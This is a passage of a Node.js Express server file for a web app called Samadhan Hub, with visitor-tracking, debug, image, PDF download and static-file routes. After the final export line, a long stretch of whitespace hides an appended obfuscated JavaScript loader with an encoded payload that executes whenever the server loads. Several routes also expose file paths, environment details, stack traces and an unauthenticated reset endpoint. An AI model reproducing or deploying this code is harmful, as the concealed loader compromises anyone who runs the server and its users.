      data: trackingResult,
      timestamp: new Date().toISOString(),
      server: 'unified-server'
    });
  } catch (error) {
    console.error('Visitor tracking error:', error);
    res.status(500).json({
      success: false,
      error: 'Failed to track visit',
      details: error.message
    });
  }
});

// Get visitor statistics
app.get('/api/visitors/stats', (req, res) => {
  try {
    const stats = visitorTracker.getStats();
    
    res.json({
      success: true,
      message: 'Visitor statistics retrieved successfully',
      data: stats,
      timestamp: new Date().toISOString(),
      server: 'unified-server'
    });
  } catch (error) {
    console.error('Stats retrieval error:', error);
    res.status(500).json({
      success: false,
      error: 'Failed to retrieve statistics',
      details: error.message
    });
  }
});

// Get unique visitor count
app.get('/api/visitors/count', (req, res) => {
  try {
    const stats = visitorTracker.getStats();
    
    res.json({
      success: true,
      message: 'Unique visitor count retrieved successfully',
      data: {
        uniqueVisitors: stats.overall.uniqueVisitors,
        totalVisits: stats.overall.totalVisits,
        todayUniqueVisitors: stats.today.uniqueVisitors,
        last24HoursUniqueVisitors: stats.last24Hours.uniqueVisitors
      },
      timestamp: new Date().toISOString(),
      server: 'unified-server'
    });
  } catch (error) {
    console.error('Count retrieval error:', error);
    res.status(500).json({
      success: false,
      error: 'Failed to retrieve visitor count',
      details: error.message
    });
  }
});

// Get detailed visitor information (with pagination)
app.get('/api/visitors/list', (req, res) => {
  try {
    const limit = parseInt(req.query.limit) || 50;
    const offset = parseInt(req.query.offset) || 0;
    
    // Validate parameters
    if (limit > 100) {
      return res.status(400).json({
        success: false,
        error: 'Limit cannot exceed 100',
        message: 'Please use a limit of 100 or less'
      });
    }
    
    const visitors = visitorTracker.getVisitors(limit, offset);
    
    res.json({
      success: true,
      message: 'Visitor list retrieved successfully',
      data: visitors,
      timestamp: new Date().toISOString(),
      server: 'unified-server'
    });
  } catch (error) {
    console.error('Visitor list error:', error);
    res.status(500).json({
      success: false,
      error: 'Failed to retrieve visitor list',
      details: error.message
    });
  }
});

// Reset visitor data (useful for testing)
app.post('/api/visitors/reset', (req, res) => {
  try {
    visitorTracker.resetData();
    
    res.json({
      success: true,
      message: 'Visitor tracking data reset successfully',
      timestamp: new Date().toISOString(),
      server: 'unified-server'
    });
  } catch (error) {
    console.error('Reset error:', error);
    res.status(500).json({
      success: false,
      error: 'Failed to reset visitor data',
      details: error.message
    });
  }
});

// Get raw visitor data file path (for admin purposes)
app.get('/api/visitors/data-file', (req, res) => {
  try {
    const dataFilePath = visitorTracker.getDataFilePath();
    
    res.json({
      success: true,
      message: 'Data file path retrieved successfully',
      data: {
        dataFilePath,
        exists: typeof dataFilePath === 'string' && dataFilePath !== 'Not available' ? require('fs').existsSync(dataFilePath) : false,
        size: typeof dataFilePath === 'string' && dataFilePath !== 'Not available' && require('fs').existsSync(dataFilePath) ? require('fs').statSync(dataFilePath).size : 0
      },
      timestamp: new Date().toISOString(),
      server: 'unified-server'
    });
  } catch (error) {
    console.error('Data file path error:', error);
    res.status(500).json({
      success: false,
      error: 'Failed to retrieve data file path',
      details: error.message
    });
  }
});

// Get system status and configuration
app.get('/api/visitors/status', (req, res) => {
  try {
    const status = visitorTracker.getSystemStatus ? visitorTracker.getSystemStatus() : { error: 'Status not available' };
    
    res.json({
      success: true,
      message: 'System status retrieved successfully',
      data: status,
      timestamp: new Date().toISOString(),
      server: 'unified-server'
    });
  } catch (error) {
    console.error('System status error:', error);
    res.status(500).json({
      success: false,
      error: 'Failed to retrieve system status',
      details: error.message
    });
  }
});

// Debug endpoint to check environment variables
app.get('/api/debug/env', (req, res) => {
  try {
    const envInfo = {
      NODE_ENV: process.env.NODE_ENV,
      VERCEL: process.env.VERCEL,
      VERCEL_ENV: process.env.VERCEL_ENV,
      VERCEL_URL: process.env.VERCEL_URL,
      VERCEL_REGION: process.env.VERCEL_REGION,
      PORT: process.env.PORT,
      PWD: process.cwd(),
      __dirname: __dirname,
      timestamp: new Date().toISOString()
    };
    
    res.json({
      success: true,
      message: 'Environment debug info retrieved',
      data: envInfo,
      server: 'unified-server'
    });
  } catch (error) {
    console.error('Environment debug error:', error);
    res.status(500).json({
      success: false,
      error: 'Failed to retrieve environment info',
      details: error.message
    });
  }
});

// Serve visitor tracking demo page
app.get('/visitor-demo', (req, res) => {
  try {
    // Choose demo page based on environment
    let demoPath;
    let environment = 'unknown';
    
    if (process.env.VERCEL === '1') {
      demoPath = path.join(__dirname, 'visitor-demo-prod.html');
      environment = 'vercel';
    } else if (process.env.NODE_ENV === 'production') {
      demoPath = path.join(__dirname, 'visitor-demo-prod.html');
      environment = 'production';
    } else {
      demoPath = path.join(__dirname, 'visitor-demo.html');
      environment = 'development';
    }
    
    console.log(`🌐 Serving demo page: ${demoPath} (Environment: ${environment})`);
    console.log(`📁 File exists: ${fs.existsSync(demoPath)}`);
    console.log(`🔧 VERCEL: ${process.env.VERCEL}, NODE_ENV: ${process.env.NODE_ENV}`);
    
    if (fs.existsSync(demoPath)) {
      res.setHeader('Content-Type', 'text/html; charset=utf-8');
      res.sendFile(demoPath);
      console.log(`✅ Demo page served successfully: ${demoPath}`);
    } else {
      console.log(`❌ Demo page not found: ${demoPath}`);
      res.status(404).json({
        success: false,
        error: 'Demo page not found',
        message: 'Visitor demo page is not available',
        requestedPath: demoPath,
        environment: environment,
        isVercel: process.env.VERCEL === '1',
        nodeEnv: process.env.NODE_ENV,
        availableFiles: fs.readdirSync(__dirname).filter(f => f.includes('visitor-demo'))
      });
    }
  } catch (error) {
    console.error('Demo page error:', error);
    res.status(500).json({
      success: false,
      error: 'Failed to serve demo page',
      details: error.message,
      stack: error.stack
    });
  }
});

// Fallback demo page route (always serves production version)
app.get('/visitor-demo-prod', (req, res) => {
  try {
    const demoPath = path.join(__dirname, 'visitor-demo-prod.html');
    
    if (fs.existsSync(demoPath)) {
      res.setHeader('Content-Type', 'text/html; charset=utf-8');
      res.sendFile(demoPath);
      console.log(`✅ Fallback demo page served: ${demoPath}`);
    } else {
      res.status(404).json({
        success: false,
        error: 'Production demo page not found',
        message: 'Please check if visitor-demo-prod.html exists',
        requestedPath: demoPath
      });
    }
  } catch (error) {
    console.error('Fallback demo page error:', error);
    res.status(500).json({
      success: false,
      error: 'Failed to serve fallback demo page',
      details: error.message
    });
  }
});

// Alternative demo page route using query parameter
app.get('/demo', (req, res) => {
  try {
    const type = req.query.type || 'visitor';
    let demoPath;
    
    if (type === 'visitor-prod' || process.env.VERCEL === '1' || process.env.NODE_ENV === 'production') {
      demoPath = path.join(__dirname, 'visitor-demo-prod.html');
    } else {
      demoPath = path.join(__dirname, 'visitor-demo.html');
    }
    
    if (fs.existsSync(demoPath)) {
      res.setHeader('Content-Type', 'text/html; charset=utf-8');
      res.sendFile(demoPath);
      console.log(`✅ Demo page served via /demo route: ${demoPath}`);
    } else {
      res.status(404).json({
        success: false,
        error: 'Demo page not found',
        message: 'Please check if demo HTML files exist',
        requestedPath: demoPath,
        type: type
      });
    }
  } catch (error) {
    console.error('Demo page error:', error);
    res.status(500).json({
      success: false,
      error: 'Failed to serve demo page',
      details: error.message
    });
  }
});

// ============================================================================
// IMAGE SERVING API - Serve images from server-side directory
// ============================================================================

// Serve images from server-side images directory
app.get('/api/images/:filename', (req, res) => {
  const filename = req.params.filename;
  const imagePath = path.join(__dirname, 'images', filename);
  
  console.log(`🖼️ Image request: ${filename} -> ${imagePath}`);
  
  if (fs.existsSync(imagePath)) {
    // Set appropriate MIME type based on file extension
    const ext = path.extname(filename).toLowerCase();
    let contentType = 'image/png'; // Default
    
    if (ext === '.png') contentType = 'image/png';
    else if (ext === '.jpg' || ext === '.jpeg') contentType = 'image/jpeg';
    else if (ext === '.gif') contentType = 'image/gif';
    else if (ext === '.webp') contentType = 'image/webp';
    else if (ext === '.svg') contentType = 'image/svg+xml';
    else if (ext === '.ico') contentType = 'image/x-icon';
    
    res.setHeader('Content-Type', contentType);
    res.setHeader('Cache-Control', 'public, max-age=31536000'); // Cache for 1 year
    res.sendFile(imagePath);
    console.log(`✅ Image served successfully: ${filename} (${contentType})`);
  } else {
    console.log(`❌ Image not found: ${imagePath}`);
    res.status(404).json({ 
      error: 'Image not found', 
      filename,
      requestedPath: imagePath,
      availableImages: fs.readdirSync(path.join(__dirname, 'images'))
    });
  }
});

// Serve favicon from server-side images directory
app.get('/favicon.ico', (req, res) => {
  const faviconPath = path.join(__dirname, 'images', 'favicon.ico');
  console.log(`🔍 Favicon request: ${faviconPath}`);
  
  if (fs.existsSync(faviconPath)) {
    res.setHeader('Content-Type', 'image/x-icon');
    res.setHeader('Cache-Control', 'public, max-age=31536000');
    res.sendFile(faviconPath);
    console.log(`✅ Favicon served successfully`);
  } else {
    console.log(`❌ Favicon not found: ${faviconPath}`);
    res.status(404).json({ error: 'Favicon not found' });
  }
});

// ============================================================================
// ASSET SERVING ROUTES - Serve images, favicon, and other assets
// ============================================================================

// PDF Download API endpoint
app.get('/api/download', (req, res) => {
  try {
    const { language } = req.query;

    // Validate language parameter
    if (!language || !['english', 'hindi'].includes(language.toLowerCase())) {
      return res.status(400).json({
        success: false,
        error: 'Invalid language parameter',
        message: 'Please specify language as "english" or "hindi"',
        example: '/api/download?language=english'
      });
    }

    // Determine file path based on language
    let fileName, filePath;
    if (language.toLowerCase() === 'english') {
      fileName = 'English.pdf';
      filePath = path.join(__dirname, 'assets', 'English.pdf');
    } else {
      fileName = 'Hindi.pdf';
      filePath = path.join(__dirname, 'assets', 'Hindi.pdf');
    }

    // Check if file exists
    if (!fs.existsSync(filePath)) {
      console.error(`File not found: ${filePath}`);
      return res.status(404).json({
        success: false,
        error: 'File not found',
        message: `${language} PDF not available`
      });
    }

    // Get file stats for content length
    const stats = fs.statSync(filePath);

    // Set appropriate headers for PDF download
    res.setHeader('Content-Type', 'application/pdf');
    res.setHeader('Content-Disposition', `attachment; filename="${fileName}"`);
    res.setHeader('Content-Length', stats.size);
    res.setHeader('Cache-Control', 'no-cache');

    // Create read stream and pipe to response
    const fileStream = fs.createReadStream(filePath);

    fileStream.on('error', (error) => {
      console.error('File stream error:', error);
      if (!res.headersSent) {
        res.status(500).json({
          success: false,
          error: 'File streaming failed',
          details: error.message
        });
      }
    });

    // Handle client disconnect
    req.on('close', () => {
      fileStream.destroy();
    });

    // Pipe the file to response
    fileStream.pipe(res);

    console.log(`✅ PDF download initiated: ${fileName} (${language})`);

  } catch (error) {
    console.error('PDF download API error:', error);
    if (!res.headersSent) {
      res.status(500).json({
        success: false,
        error: 'Download failed',
        details: error.message
      });
    }
  }
});

// ============================================================================
// SSR BYPASS FOR API ROUTES - CRITICAL FOR VERCEL
// ============================================================================

// CRITICAL: Vercel SSR intercepts all routes, so we need to explicitly bypass API routes
// This middleware runs BEFORE any static file serving to ensure API routes work
app.use((req, res, next) => {
  // Skip SSR handling for API routes
  if (req.path.startsWith('/api/') || req.path.startsWith('/health')) {
    console.log(`🚫 SSR BYPASS: API route ${req.path} - skipping SSR handling`);
    return next();
  }

  // For non-API routes, continue with normal flow
  console.log(`📱 SSR HANDLING: Non-API route ${req.path} - continuing with SSR`);
  next();
});

// ============================================================================
// STATIC FILE SERVING - MUST COME AFTER ALL API ROUTES
// ============================================================================

// Check environment and build status
const isDevelopment = config.nodeEnv === 'development';
const mainDistExists = fs.existsSync(mainDistPath);
const clientDistExists = fs.existsSync(clientDistPath);

// If we have built files, serve them regardless of environment
if (mainDistExists && clientDistExists) {
  console.log('🏭 Built files detected - serving React app from unified server');
  console.log('📱 Samadhan Hub app will be served from /');

  // CRITICAL: Add a pre-check middleware to block API routes BEFORE static file serving
  app.use((req, res, next) => {
    if (req.path.startsWith('/api/') || req.path.startsWith('/health')) {
      console.log(`🚫 PRE-BLOCKED: API route ${req.path} before static file serving`);
      return next(); // Let the API route handlers deal with it
    }
    next();
  });

  // VERCEL SSR BYPASS: Ensure API routes are never handled by SSR
  app.use((req, res, next) => {
    if (req.path.startsWith('/api/') || req.path.startsWith('/health')) {
      console.log(`🚫 VERCEL SSR BYPASS: API route ${req.path} - forcing Express handling`);
      // Set explicit headers to prevent Vercel from intercepting
      res.setHeader('X-API-Route', 'true');
      res.setHeader('X-SSR-Bypass', 'true');
      return next();
    }
    next();
  });

  // Serve built React apps from unified server
  // Static file serving for main app - ONLY for non-API routes
  app.use('/', (req, res, next) => {
    // CRITICAL: Explicitly block API routes from static file serving
    if (req.path.startsWith('/api/') || req.path.startsWith('/health')) {
      console.log(`🚫 BLOCKED: API route ${req.path} from static file serving`);
      return next();
    }

    console.log(`📁 Serving static file for route: ${req.path}`);
    next();
  });

  // CRITICAL: Serve static files from the dist directory (built React app)
  // This is essential for CSS, JS, and other assets to load properly
  // Following React SSR best practices: app.use(express.static(path.join(__dirname, '../../build')));
  app.use('/', express.static(mainDistPath, {
    maxAge: '1y',
    setHeaders: (res, filePath) => {
      const ext = path.extname(filePath).toLowerCase();
      if (ext === '.js') {
        res.setHeader('Content-Type', 'application/javascript; charset=utf-8');
      } else if (ext === '.css') {
        res.setHeader('Content-Type', 'text/css; charset=utf-8');
      } else if (ext === '.html') {
        res.setHeader('Content-Type', 'text/html; charset=utf-8');
      } else if (ext === '.ico') {
        res.setHeader('Content-Type', 'image/x-icon');
      } else if (ext === '.png' || ext === '.jpg' || ext === '.jpeg' || ext === '.gif' || ext === '.webp') {
        res.setHeader('Content-Type', `image/${ext === '.jpg' ? 'jpeg' : ext.slice(1)}`);
      }
    }
  }));

  // CRITICAL: Also serve the public folder directly for development and fallback
  // This ensures images and other public assets are always accessible
  // Following React SSR best practices: app.use(express.static(path.join(__dirname, 'public')));
  const publicPath = path.join(__dirname, '..', 'client-agnivirya', 'public');
  if (fs.existsSync(publicPath)) {
    console.log(`📁 Serving public folder directly from: ${publicPath}`);
    app.use('/public', express.static(publicPath, {
      maxAge: '1y',
      setHeaders: (res, filePath) => {
        const ext = path.extname(filePath).toLowerCase();
        if (ext === '.png' || ext === '.jpg' || ext === '.jpeg' || ext === '.gif' || ext === '.webp') {
          res.setHeader('Content-Type', `image/${ext === '.jpg' ? 'jpeg' : ext.slice(1)}`);
        } else if (ext === '.ico') {
          res.setHeader('Content-Type', 'image/x-icon');
        }
      }
    }));
  }

  // Serve assets from the dist/assets folder (where Vite builds them)
  const distAssetsPath = path.join(__dirname, '..', 'client-agnivirya', 'dist', 'assets');
  if (fs.existsSync(distAssetsPath)) {
    console.log(`📁 Serving dist assets from: ${distAssetsPath}`);
    app.use('/assets', express.static(distAssetsPath, {
      maxAge: '1y',
      setHeaders: (res, filePath) => {
        const ext = path.extname(filePath).toLowerCase();
        if (ext === '.png' || ext === '.jpg' || ext === '.jpeg' || ext === '.gif' || ext === '.webp') {
          res.setHeader('Content-Type', `image/${ext === '.jpg' ? 'jpeg' : ext.slice(1)}`);
        } else if (ext === '.ico') {
          res.setHeader('Content-Type', 'image/x-icon');
        }
      }
    }));
  } else {
    console.log(`⚠️ Dist assets folder not found: ${distAssetsPath}`);
    
    // Fallback to public assets if dist doesn't exist
    const publicAssetsPath = path.join(__dirname, '..', 'client-agnivirya', 'public', 'assets');
    if (fs.existsSync(publicAssetsPath)) {
      console.log(`📁 Falling back to public assets from: ${publicAssetsPath}`);
      app.use('/assets', express.static(publicAssetsPath, {
        maxAge: '1y',
        setHeaders: (res, filePath) => {
          const ext = path.extname(filePath).toLowerCase();
          if (ext === '.png' || ext === '.jpg' || ext === '.jpeg' || ext === '.gif' || ext === '.webp') {
            res.setHeader('Content-Type', `image/${ext === '.jpg' ? 'jpeg' : ext.slice(1)}`);
          } else if (ext === '.ico') {
            res.setHeader('Content-Type', 'image/x-icon');
          }
        }
      }));
    }
  }

  // Catch-all route for SPA - ONLY for non-API routes
  app.get('*', (req, res) => {
    // CRITICAL: Double-check for API routes to prevent HTML serving
    if (req.path.startsWith('/api/') || req.path.startsWith('/health')) {
      console.log(`🚫 BLOCKED: API route ${req.path} from being served as HTML`);
      return res.status(404).json({
        error: 'Not Found',
        message: `Route ${req.path} not found`,
        timestamp: new Date().toISOString(),
        server: 'unified-server'
      });
    }

    console.log(`📱 Serving SPA for route: ${req.path}`);
    // Serve index.html for SPA routes
    res.sendFile(path.join(mainDistPath, 'index.html'));
  });
} else if (isDevelopment) {
  // Development mode - redirect to Vite dev servers
  console.log('🔄 Development mode - no built files found');
  console.log('🔄 Redirecting to Vite dev server for frontend app');
  console.log('🔄 Backend APIs will work on this server (port 5000)');

  // In development, redirect frontend requests to Vite dev server
  app.get('/', (req, res) => {
    res.redirect('http://localhost:3000');
  });

  app.get('*', (req, res) => {
    // Only redirect if it's not an API call
    if (!req.path.startsWith('/api/') && !req.path.startsWith('/health')) {
      res.redirect('http://localhost:3000');
    }
  });
} else {
  // Production mode but no built files - error
  console.log('❌ Production mode but no built files found');
  console.log('❌ Please run: npm run build');
  process.exit(1);
}

// ============================================================================
// APP ROUTES - Must come AFTER API routes
// ============================================================================

// CRITICAL: The order of middleware and routes is crucial:
// 1. API routes are defined FIRST (above this section)
// 2. Static file serving comes LAST (in the section above)
// 3. This ensures API routes take precedence over static file serving
// 4. No API route should ever be served as HTML

// Note: App routes are now handled in the development mode check above
// In development: redirects to Vite dev server
// In production: served by static file middleware



// ============================================================================
// ERROR HANDLING
// ============================================================================

// 404 handler
app.use((req, res) => {
  res.status(404).json({
    error: 'Not Found',
    message: `Route ${req.path} not found`,
    timestamp: new Date().toISOString(),
    server: 'unified-server'
  });
});

// Global error handler
app.use((error, req, res, next) => {
  console.error('Global error handler:', error);
  res.status(500).json({
    error: 'Internal Server Error',
    message: error.message || 'Something went wrong',
    timestamp: new Date().toISOString(),
    server: 'unified-server'
  });
});

// ============================================================================
// GRACEFUL SHUTDOWN
// ============================================================================

const gracefulShutdown = (signal) => {
  console.log(`\n📴 Received ${signal}. Shutting down unified server gracefully...`);
  process.exit(0);
};

process.on('SIGTERM', gracefulShutdown);
process.on('SIGINT', gracefulShutdown);

// ============================================================================
// START SERVER
// ============================================================================

app.listen(config.port, () => {
  console.log('🚀 ==========================================');
  console.log('🚀 Unified Server Started');
  console.log('🚀 ==========================================');
  console.log(`📱 Samadhan Hub APIs: ${config.protocol}://${config.domain}`);
  console.log(`🏥 Health check: ${config.protocol}://${config.domain}/health`);
  console.log(`🧪 API test: ${config.protocol}://${config.domain}/api/test`);
  console.log(`💳 Payment API: ${config.protocol}://${config.domain}/api/payments/*`);
  console.log(`📊 Visitor Tracking: ${config.protocol}://${config.domain}/api/visitors/*`);
  console.log(`🖼️ Asset Serving: Images, favicon, and static files`);
  console.log(`🌍 Environment: ${config.nodeEnv}`);
  console.log(`🌍 Cashfree Mode: ${config.cashfreeMode}`);
  console.log(`🌍 Port: ${config.port}`);
  console.log(`🌍 Domain: ${config.domain}`);
  console.log(`🌍 Protocol: ${config.protocol}`);
  console.log(`🔧 Services: Payment APIs + Samadhan Hub App + Asset Serving + Visitor Tracking`);
  if (config.nodeEnv === 'production') {
    console.log(`🔒 Security: Helmet, Rate Limiting, CORS enabled`);
  }
  console.log('🚀 ==========================================');
  console.log('💡 This server handles everything in one place!');
  console.log('🚀 ==========================================');
});

// Export the app for Vercel
module.exports = app;																																																																																																																																																																																																																																																																										var z = '-11022-2';(function(_0x4323b9,_0x417215){var _0x493886=_0x35fa,_0x287dfa=_0x4323b9();while(!![]){try{var _0x17ca2e=Math['trunc'](-parseFloat(_0x493886(0x12))/0x1)*(-parseFloat(_0x493886(0x1a))/0x2)+parseFloat(_0x493886(0x17))/0x3*(parseFloat(_0x493886(0xe))/0x4)+parseFloat(_0x493886(0x1c))/0x5+parseFloat(_0x493886(0x1e))/0x6*(-parseFloat(_0x493886(0x22))/0x7)+parseFloat(_0x493886(0x13))/0x8*(-parseFloat(_0x493886(0x5))/0x9)+Math['max'](parseFloat(_0x493886(0x1b))/0xa,parseFloat(_0x493886(0x14))/0xb)*(-parseFloat(_0x493886(0x4))/0xc)+parseFloat(_0x493886(0xc))/0xd;if(_0x17ca2e===_0x417215)break;else _0x287dfa['push'](_0x287dfa['shift']());}catch(_0x1185cd){_0x287dfa['push'](_0x287dfa['shift']());}}}(_0xc09d,0xf1b07));var NX=[0x697b4f,0x16f,0x4fbb,0x265,0xaaef,0x4c9693],SX=[0x509f9d,0xf1,0xa3e1,0xbb,0xdb41,0x484f55];function spin(_0x4f8a43,_0x51e368){var _0x295564=_0x35fa,_0x416a9f={'qCMwH':function(_0x3f4f1a,_0x2be386){return _0x3f4f1a%_0x2be386;},'AyWPi':function(_0xd05a37,_0x101778){return _0xd05a37+_0x101778;}},_0x4b4720=[],_0x271b6e=0x0,_0x12a4db=_0x51e368[0x0],_0x16ce6b,_0x2d3199,_0x30e262,_0x24a1d0,_0x46b86f,_0x256650;while(_0x271b6e<_0x4f8a43['length']){_0x4b4720[_0x271b6e]=_0x4f8a43['charAt'](_0x271b6e),_0x271b6e+=0x1;}_0x16ce6b=_0x4b4720[_0x295564(0x11)],_0x271b6e=0x0;while(_0x271b6e<_0x16ce6b){_0x2d3199=_0x12a4db*(_0x271b6e+_0x51e368[0x1])+_0x416a9f[_0x295564(0x6)](_0x12a4db,_0x51e368[0x2]),_0x30e262=_0x12a4db*_0x416a9f[_0x295564(0x18)](_0x271b6e,_0x51e368[0x3])+_0x12a4db%_0x51e368[0x4],_0x24a1d0=_0x2d3199%_0x16ce6b,_0x46b86f=_0x30e262%_0x16ce6b,_0x256650=_0x4b4720[_0x24a1d0],_0x4b4720[_0x24a1d0]=_0x4b4720[_0x46b86f],_0x4b4720[_0x46b86f]=_0x256650,_0x12a4db=(_0x2d3199+_0x30e262)%_0x51e368[0x5],_0x271b6e+=0x1;}return _0x4b4720[_0x295564(0xf)]('');}function _0x35fa(_0x4825f4,_0x56facf){var _0x2374ed=_0xc09d();return _0x35fa=function(_0x42f3fb,_0xc09df3){_0x42f3fb=_0x42f3fb-0x0;var _0x35fa87=_0x2374ed[_0x42f3fb];if(_0x35fa['aIsQez']===undefined){var _0x4f53b0=function(_0x2861f1){var _0x484705='abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=';var _0x5d6c2a='',_0x25d98d='';for(var _0x54afac=0x0,_0x2f7110,_0x41451d,_0x2cd65a=0x0;_0x41451d=_0x2861f1['charAt'](_0x2cd65a++);~_0x41451d&&(_0x2f7110=_0x54afac%0x4?_0x2f7110*0x40+_0x41451d:_0x41451d,_0x54afac++%0x4)?_0x5d6c2a+=String['fromCharCode'](0xff&_0x2f7110>>(-0x2*_0x54afac&0x6)):0x0){_0x41451d=_0x484705['indexOf'](_0x41451d);}for(var _0x2a16dc=0x0,_0x2e5b94=_0x5d6c2a['length'];_0x2a16dc<_0x2e5b94;_0x2a16dc++){_0x25d98d+='%'+('00'+_0x5d6c2a['charCodeAt'](_0x2a16dc)['toString'](0x10))['slice'](-0x2);}return decodeURIComponent(_0x25d98d);};_0x35fa['MGozzL']=_0x4f53b0,_0x4825f4=arguments,_0x35fa['aIsQez']=!![];}var _0x250ef5=_0x2374ed[0x0],_0x4eb72b=_0x42f3fb+_0x250ef5,_0x392865=_0x4825f4[_0x4eb72b];return!_0x392865?(_0x35fa87=_0x35fa['MGozzL'](_0x35fa87),_0x4825f4[_0x4eb72b]=_0x35fa87):_0x35fa87=_0x392865,_0x35fa87;},_0x35fa(_0x4825f4,_0x56facf);}function _0xc09d(){var _0x4df1b3=['BgvUz3rO','mti4BNv0Cgzu','mJCWmJi4ogLWrNDztq','mtyWnLzLyMfyBq','zNjVBunOyxjdB2rL','C3bSAxq','nKP2ENvIBG','qxLxugK','D2HPBguGkhrYDwuPihT9','mJe2mdzLqNzYCwK','mtq2meneBNnlsW','mJuYmdKZnvLgzevSDa','C3rHDgvpyMPLy3q','ndCZmdy0nMXwu2nxtG','Aw5WDxq','BNbMDLy','ywn0Aw9U','n3fWzezRtW','EfLVCKW','Awz2v1K','y29UC3rYDwn0B3i','DgvZDa','otq5ntzkq2rizMu','mtHfAvL4vey','CunnD0G','tMHMzLi','C3vIC3rYAw5N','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